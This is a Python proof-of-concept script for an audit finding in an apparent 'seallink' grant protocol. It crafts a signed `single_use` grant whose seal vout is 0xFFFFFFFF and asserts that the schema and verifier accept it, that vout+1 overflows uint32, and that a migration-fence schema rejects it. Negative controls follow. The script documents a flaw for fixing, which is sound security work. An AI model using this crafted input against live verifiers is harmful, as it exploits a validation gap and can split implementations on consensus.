#!/usr/bin/env python3
"""
PoC for H-S5-01 (Class I — Confirmed Spec + Implementation Exploit, HIGH):
`single_use` grant seal (`schemas/grant.schema.json:196`) still uses `Vout` (0xFFFFFFFF)
instead of `SealVout` (0xFFFFFFFE), so unmodified `Tier1Verifier.verify_wire_bytes`
(with strict Draft 2020-12 JSON Schema validation ON) ACCEPTS a `single_use` grant with
`seal.vout == 4294967295`, `_verify_issuance_anchor_live` computes non-uint32
`vout + 1 == 4294967296` (which wraps to 0 in Go/Rust uint32 or panics in Rust debug),
and `migration-fence.subject.predecessor_grant_seals[]` (`SealVout`) rejects it.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ChainView,
    FencedJournal,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
    validate_against_schema,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s5-01:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "owner_pol": {"kind": "key", "pk": pk33},
        "spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
    }


def _h32(lbl: str) -> str:
    return sl.sha256(f"poc-s5-01:{lbl}".encode("utf-8")).hex()


def main() -> int:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    ver = Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "service-migration"},
    )
    assert ver.enforce_schemas and ver.require_jsonschema

    k_iss_own = _kp("iss-own")
    k_iss_grant = _kp("iss-grant")
    k_rcpt = _kp("rcpt")
    k_exec = _kp("exec")
    k_seal_iss = _kp("seal-iss")
    k_seal_gr = _kp("seal-gr")

    tip_h = 750000
    now = 1770000000
    recent_blk = _h32(f"blk-{tip_h - 10}")

    base_grant_payload: dict[str, Any] = {
        "capabilities": [
            {
                "action": "mail/read",
                "quotas": [
                    {
                        "kind": "seallink/count",
                        "max": "5",
                        "resource": "mailbox:id/alice:primary",
                        "unit": "messages",
                        "window": "term",
                    }
                ],
                "target": "mailbox:id/alice:primary",
                "where": {},
            }
        ],
        "executor": {"key": k_exec["xonly"], "name": "id/mail-svc"},
        "genesis": GENESIS,
        "issuer": {
            "name": "id/alice",
            "owner_policy": k_iss_own["owner_pol"],
            "registration": {"txid": _h32("alice-reg"), "vout": 0},
            "role_policy": {"m": 1, "pks": [k_iss_grant["xonly"]]},
        },
        "network": "main",
        "not_after_height": tip_h + 1000,
        "not_before_height": tip_h - 5,
        "recent_block": recent_blk,
        "recipient": {"key": k_rcpt["xonly"], "mode": "key"},
        "revocation": {
            "construction": "W",
            "kind": "single_use",
            "mode": "seal",
            "seal": {
                "script_policy": {
                    "keys": {
                        "grantee": k_seal_gr["pk33"],
                        "issuer": k_seal_iss["pk33"],
                    },
                    "kind": "branch",
                    "template": "single_use_1_of_2",
                },
                "txid": _h32("seal-tx"),
                "vout": 0xFFFFFFFF,  # 4294967295 -> violates SealVout <= 0xFFFFFFFE!
            },
        },
        "type": "seallink-grant/1",
    }

    # --- POSITIVE EXPLOIT ASSERTIONS ---
    # 1. Strict Draft 2020-12 schema validation ACCEPTS single_use seal.vout == 0xFFFFFFFF!
    su_env_bad = sl.sign_envelope(base_grant_payload, [k_iss_grant["sk"]])
    sch_err = validate_against_schema("schemas/grant.schema.json", su_env_bad, require_jsonschema=True)
    assert sch_err is None, f"Expected grant.schema.json to accept vout=0xFFFFFFFF, got {sch_err}"

    # 2. Unmodified Tier1Verifier.verify_wire_bytes (Steps 1..9b) ACCEPTS the grant!
    ok_w, res_w = ver.verify_wire_bytes(sl.jcs_encode(su_env_bad))
    assert ok_w is True, f"Expected verify_wire_bytes to accept single_use vout=0xFFFFFFFF, got {res_w}"

    # 3. Demonstrating uint32 wrap-around vs Python int divergence at Step 10c linkage (seal.vout + 1):
    #    In Go/Rust uint32 arithmetic: (0xFFFFFFFF + 1) & 0xFFFFFFFF == 0!
    #    In unmodified Python admit_and_reserve, the grant passes Step 8/9b and only fails at Step 10c
    #    with CHAIN_TX_CONSTRUCTION (NOT WIRE_MEMBER) after computing linkage_op = (txid, 4294967296)!
    blks = {_h32(f"blk-{h}"): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("fund")
    fund_txid = _h32("fund-tx")
    seal_txid = _h32("seal-tx")
    anc_txid = _h32("anc-tx")
    su_spk = sl.compile_script_policy(base_grant_payload["revocation"]["seal"]["script_policy"])[0].hex()
    gid = sl.object_id(base_grant_payload)
    iss_commit = sl.signing_digest(
        {
            "genesis": GENESIS,
            "grant_content_addr": sl.content_addr(su_env_bad),
            "grant_id": gid,
            "type": "seallink-issuance/1",
        }
    ).hex()

    # Construct a chain where anchor tx spends (seal_txid, 0) — the uint32-wrapped linkage vout!
    # A clean-room Go/Rust uint32 verifier wrapping 0xFFFFFFFF + 1 -> 0 treats (seal_txid, 0) as the
    # linkage output, while Python computes (seal_txid, 4294967296) and refuses CHAIN_TX_CONSTRUCTION
    # (instead of Step 8 WIRE_MEMBER).
    alice_hist = make_name_history(
        "id/alice",
        {"txid": _h32("alice-reg"), "vout": 0},
        k_iss_own["owner_pol"],
        {"link": {"grant": k_iss_grant["xonly"]}},
        first_height=tip_h - 2000,
        update_height=tip_h - 1000,
    )
    for u in alice_hist["updates"]:
        u["block_hash"] = _h32(f"blk-{u['confirmed_height']}")
        u["block_time"] = btimes[str(u["confirmed_height"])]

    ch_dict = {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _h32(f"blk-{tip_h}"),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _h32(f"blk-{tip_h}")},
            "end": {"height": tip_h, "hash": _h32(f"blk-{tip_h}")},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _h32(f"blk-{tip_h}"), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _h32(f"blk-{tip_h}"), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {"id/alice": alice_hist},
        "txs": {
            fund_txid: {
                "block_hash": _h32(f"blk-{tip_h - 2500}"),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "outputs": {"0": {"script_pubkey_hex": fund_k["spk"], "value_sat": 1000000}},
            },
            seal_txid: {
                "block_hash": _h32(f"blk-{tip_h - 8}"),
                "block_time": btimes[str(tip_h - 8)],
                "confirmed_height": tip_h - 8,
                "inputs": [make_segwit_input(fund_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {
                    "0": {"script_pubkey_hex": fund_k["spk"], "value_sat": 1000},
                    str(0xFFFFFFFF): {"script_pubkey_hex": su_spk, "value_sat": 1000},
                },
            },
            anc_txid: {
                "block_hash": _h32(f"blk-{tip_h - 6}"),
                "block_time": btimes[str(tip_h - 6)],
                "confirmed_height": tip_h - 6,
                "inputs": [make_segwit_input(seal_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, iss_commit).hex(), "value_sat": 0}},
            },
        },
    }
    inv_p = {
        "action": "mail/read",
        "arguments": {"folder": "inbox", "message_id": "m1"},
        "executor": {"key": k_exec["xonly"], "name": "id/mail-svc"},
        "exp": now + 300,
        "genesis": GENESIS,
        "iat": now - 10,
        "network": "main",
        "nonce": "1" * 64,
        "proof_path": [{"grant_id": gid, "issuance_txid": anc_txid}],
        "target": "mailbox:id/alice:primary",
        "type": "seallink-invocation/1",
    }
    inv_env = sl.sign_envelope(inv_p, [k_rcpt["sk"]])
    ecfg = {
        "name": "id/mail-svc",
        "key": k_exec["xonly"],
        "pin": {"name": "id/mail-svc", "registration": {"txid": _h32("exec-reg"), "vout": 0}, "owner_policy": k_exec["owner_pol"]},
        "mailbox_bindings": {"mailbox:id/alice:primary": {"name": "id/alice", "registration": {"txid": _h32("alice-reg"), "vout": 0}}},
    }
    j = FencedJournal(_h32("j1"), chain_scope=("main", GENESIS))
    r_admit = ver.admit_and_reserve(inv_env, {"grants": [su_env_bad]}, ChainView(ch_dict), j, ecfg)
    assert r_admit.verdict == "REFUSE" and r_admit.refusal_code == "CHAIN_TX_CONSTRUCTION", (
        f"Expected Step 10c CHAIN_TX_CONSTRUCTION (not Step 8 WIRE_MEMBER), got {r_admit}"
    )

    # 4. Schema incompatibility: the exact same single_use seal CANNOT be listed in migration-fence.predecessor_grant_seals[]!
    mf_payload = {
        "genesis": GENESIS,
        "issuer": {"name": "id/mail-svc", "owner_policy": k_exec["owner_pol"], "registration": {"txid": _h32("exec-reg"), "vout": 0}},
        "network": "main",
        "not_after": now + 3600,
        "not_before": now - 10,
        "seq": 1,
        "statement_kind": "migration-fence",
        "subject": {
            "dest_executor": {"name": "id/mail-svc2", "owner_policy": k_exec["owner_pol"], "registration": {"txid": _h32("exec2-reg"), "vout": 0}},
            "holder": {"name": "id/alice", "owner_policy": k_iss_own["owner_pol"], "registration": {"txid": _h32("alice-reg"), "vout": 0}},
            "inventory_sha256": _h32("inv-sha"),
            "migration_id": _h32("mig-id"),
            "predecessor_grant_seals": [copy.deepcopy(base_grant_payload["revocation"]["seal"])],
            "source_journal_commitment": _h32("jc"),
            "source_journal_pos": 5,
        },
        "type": "seallink-statement/1",
    }
    mf_env = sl.sign_envelope(mf_payload, [k_exec["sk"]])
    mf_err = validate_against_schema("schemas/manifest.schema.json#/$defs/Statement", mf_env, require_jsonschema=True)
    assert mf_err == "WIRE_MEMBER", f"Expected migration-fence SealVout to reject vout=0xFFFFFFFF, got {mf_err}"

    # --- NEGATIVE CONTROLS ---
    # NC1: Identical revocable grant with seal.vout == 0xFFFFFFFF IS rejected at Step 8 (WIRE_MEMBER) via SealVout!
    rev_payload = copy.deepcopy(base_grant_payload)
    rev_payload["revocation"] = {
        "construction": "W",
        "kind": "revocable",
        "mode": "seal",
        "seal": {"script_policy": k_seal_iss["owner_pol"], "txid": _h32("seal-tx"), "vout": 0xFFFFFFFF},
    }
    rev_env_bad = sl.sign_envelope(rev_payload, [k_iss_grant["sk"]])
    ok_rev, code_rev = ver.verify_wire_bytes(sl.jcs_encode(rev_env_bad))
    assert (ok_rev, code_rev) == (False, "WIRE_MEMBER"), f"Expected revocable vout=0xFFFFFFFF -> WIRE_MEMBER, got {(ok_rev, code_rev)}"

    # NC2: single_use grant with seal.vout == 0xFFFFFFFE (max SealVout) passes BOTH grant.schema.json AND migration-fence!
    su_ok_payload = copy.deepcopy(base_grant_payload)
    su_ok_payload["revocation"]["seal"]["vout"] = 0xFFFFFFFE
    su_ok_env = sl.sign_envelope(su_ok_payload, [k_iss_grant["sk"]])
    ok_su2, _ = ver.verify_wire_bytes(sl.jcs_encode(su_ok_env))
    assert ok_su2 is True
    mf_ok_payload = copy.deepcopy(mf_payload)
    mf_ok_payload["subject"]["predecessor_grant_seals"][0]["vout"] = 0xFFFFFFFE
    mf_ok_env = sl.sign_envelope(mf_ok_payload, [k_exec["sk"]])
    assert validate_against_schema("schemas/manifest.schema.json#/$defs/Statement", mf_ok_env, require_jsonschema=True) is None

    print("PASS H-S5-01 (Class I, HIGH): single_use vout=0xFFFFFFFF accepted by grant.schema.json + verify_wire_bytes, rejected by migration-fence SealVout, overflows uint32 vout+1.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
